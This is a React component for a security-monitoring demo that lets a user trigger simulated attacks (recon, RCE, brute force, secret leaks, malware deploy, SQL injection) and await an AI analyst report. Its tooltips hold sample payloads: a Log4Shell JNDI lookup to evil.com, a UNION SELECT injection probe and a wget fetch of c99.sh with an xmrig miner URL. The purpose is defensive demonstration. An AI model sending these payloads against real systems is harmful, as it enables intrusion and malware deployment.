"use client";

import { toast } from "sonner";
import { notifyAttackEnd, notifyAttackStart, useAttackStatus } from "@/lib/attack-events";
import {
  Zap,
  ChevronDown,
  Bug,
  KeyRound,
  Lock,
  Search,
  ShieldAlert,
  Terminal,
  type LucideIcon,
} from "lucide-react";
import { cn } from "@/lib/utils";
import {
  DropdownMenu,
  DropdownMenuContent,
  DropdownMenuItem,
  DropdownMenuTrigger,
} from "@/components/ui/dropdown-menu";
import {
  Tooltip,
  TooltipContent,
  TooltipProvider,
  TooltipTrigger,
} from "@/components/ui/tooltip";

type Category =
  | "rce_probe"
  | "scanner_probe"
  | "malware_deploy"
  | "secret_exposure"
  | "auth_brute_force"
  | "sqli_error";

type ModeItem = {
  id: string;
  category: Category;
  icon: LucideIcon;
  label: string;
  hint: string;
  description: string;
  example: string;
  estMs: number;
};

const CATEGORIES: ModeItem[] = [
  {
    id: "scanner_probe",
    category: "scanner_probe",
    icon: Search,
    label: "Reconnaissance",
    hint: "rapid 404 sweeps",
    description:
      "Scanner probing for common sensitive paths — the precursor to any real attack. Bursts of 404s against paths like /.env, /.git/config, /wp-admin, /actuator.",
    example: 'GET /.env 404 · GET /.git/config 404',
    estMs: 3500,
  },
  {
    id: "rce_probe",
    category: "rce_probe",
    icon: Terminal,
    label: "Remote Code Execution",
    hint: "Log4Shell / shell inject",
    description:
      "Classic RCE payloads: Log4Shell JNDI lookups, Python eval, shell injection patterns. The Mirai-family botnet's first move post-recon.",
    example: 'GET /search?q=${jndi:ldap://evil.com/a}',
    estMs: 2500,
  },
  {
    id: "auth_brute_force",
    category: "auth_brute_force",
    icon: Lock,
    label: "Credential Attack",
    hint: "brute force logins",
    description:
      "50+ failed login attempts from one source in a short window. Single-line matches plus frequency threshold.",
    example: 'POST /login 401 (×50)',
    estMs: 5000,
  },
  {
    id: "secret_exposure",
    category: "secret_exposure",
    icon: KeyRound,
    label: "Secret Exposure",
    hint: "leaked API keys",
    description:
      "API keys, DB passwords, JWT tokens accidentally printed to stdout. Highest severity — the app leaked a secret into its own logs.",
    example: 'sk-proj-abc… in log output',
    estMs: 2500,
  },
  {
    id: "malware_deploy",
    category: "malware_deploy",
    icon: Bug,
    label: "Malware Deploy",
    hint: "payload + miner",
    description:
      "Commodity-botnet fetch of c99.sh and xmrig cryptominer stratum URLs. Indicates a post-breach foothold attempting persistence.",
    example: 'wget http://…/c99.sh · xmrig stratum+tcp://',
    estMs: 4000,
  },
  {
    id: "sqli_error",
    category: "sqli_error",
    icon: ShieldAlert,
    label: "SQL Injection",
    hint: "DB error signatures",
    description:
      "UNION SELECT attempts, unterminated quotes, DROP TABLE probes bubbling up as query errors from the database layer.",
    example: "?id=1' UNION SELECT null--",
    estMs: 2500,
  },
];

export function SimulateButton() {
  const attack = useAttackStatus();
  // Any in-flight attack OR pending AI report (fired from this button OR the
  // ⌘K palette) disables every simulate action. Report generation can take
  // 15–40s after logs go quiet; firing again before the report lands produces
  // overlapping Gemini runs and confusing UI state.
  const disabled = attack.busy;

  async function runMode(item: ModeItem) {
    // Seed global firing state — end is data-driven from log activity.
    notifyAttackStart(item.label, item.estMs);

    try {
      const r = await fetch(
        `/api/agent/api/demo/attack?category=${encodeURIComponent(item.category)}`,
        { method: "POST" },
      );
      if (!r.ok) {
        toast.error(`${item.label} failed (${r.status})`);
        notifyAttackEnd();
      } else {
        toast.success(`${item.label} firing…`);
      }
    } catch {
      toast.error("Agent unreachable");
      notifyAttackEnd();
    }
  }

  const busyLabel = attack.firing
    ? `Firing: ${attack.label}…`
    : attack.awaitingReport
      ? "Analyzing…"
      : attack.reason === "rateLimited"
        ? "Rate-limited"
        : null;

  const disabledTooltip = attack.firing
    ? `Attack in progress — logs are still streaming from ${attack.label}. Wait for the AI analyst report to land before firing the next one.`
    : attack.awaitingReport
      ? "AI analyst is classifying the current incident. Simulate re-enables as soon as the report is ready."
      : attack.reason === "rateLimited"
        ? "AI analyst rate-limit (60 reports/hour) recently hit — cooling down before the next run."
          : "Pick an attack category";

  return (
    <TooltipProvider delay={350}>
      <Tooltip>
        <DropdownMenu>
          <TooltipTrigger
            render={
              <DropdownMenuTrigger
                render={
                  <button
                    type="button"
                    disabled={disabled}
                    aria-label="Simulate attack"
                    className={cn(
                      "relative inline-flex h-8 items-center gap-1.5 border px-3 text-[12.5px] font-medium transition-opacity",
                      disabled
                        ? "cursor-not-allowed border-primary/50 bg-primary/70 text-primary-foreground/80 opacity-80"
                        : "border-primary bg-primary text-primary-foreground hover:bg-primary/90",
                    )}
                  >
                    {(attack.firing || attack.awaitingReport) && (
                      <span
                        aria-hidden
                        className="absolute left-1.5 top-1/2 h-1.5 w-1.5 -translate-y-1/2 rounded-full bg-primary-foreground/90 animate-pulse"
                      />
                    )}
                    <Zap
                      className={cn(
                        "h-3.5 w-3.5",
                        (attack.firing || attack.awaitingReport) && "ml-2.5",
                      )}
                      strokeWidth={2.25}
                    />
                    {busyLabel ?? "Simulate attack"}
                    <ChevronDown className="ml-0.5 h-3.5 w-3.5" strokeWidth={2} />
                  </button>
                }
              />
            }
          />
          <TooltipContent side="bottom" align="end" className="max-w-xs">
            <div className="text-[11.5px] leading-relaxed">{disabledTooltip}</div>
          </TooltipContent>
          <DropdownMenuContent align="end" sideOffset={6} className="w-72 p-1">
            <div className="px-2 py-1.5 type-caption text-muted-foreground">Attack category</div>
            {CATEGORIES.map((c) => (
              <ModeRow key={c.id} item={c} onRun={runMode} disabled={disabled} />
            ))}
          </DropdownMenuContent>
        </DropdownMenu>
      </Tooltip>
    </TooltipProvider>
  );
}

function ModeRow({
  item,
  onRun,
  disabled,
}: {
  item: ModeItem;
  onRun: (m: ModeItem) => void;
  disabled: boolean;
}) {
  const Icon = item.icon;

  return (
    <Tooltip>
      <TooltipTrigger
        render={
          <DropdownMenuItem
            onClick={() => onRun(item)}
            disabled={disabled}
            className="flex items-start gap-2.5 px-2 py-1.5"
          >
            <Icon className="mt-0.5 h-3.5 w-3.5 shrink-0 text-primary" strokeWidth={1.75} />
            <div className="flex-1 min-w-0">
              <span className="text-[13px] text-foreground">{item.label}</span>
              <div className="text-[11px] text-muted-foreground truncate">{item.hint}</div>
            </div>
          </DropdownMenuItem>
        }
      />
      <TooltipContent side="left" sideOffset={12} align="start" className="max-w-xs">
        <div className="space-y-1.5">
          <div className="font-medium">{item.label}</div>
          <div className="opacity-90">{item.description}</div>
          <div className="border-t border-background/20 pt-1.5">
            <div className="text-[10px] uppercase tracking-wider opacity-60">Example</div>
            <div className="font-mono text-[11px] opacity-90">{item.example}</div>
          </div>
        </div>
      </TooltipContent>
    </Tooltip>
  );
}
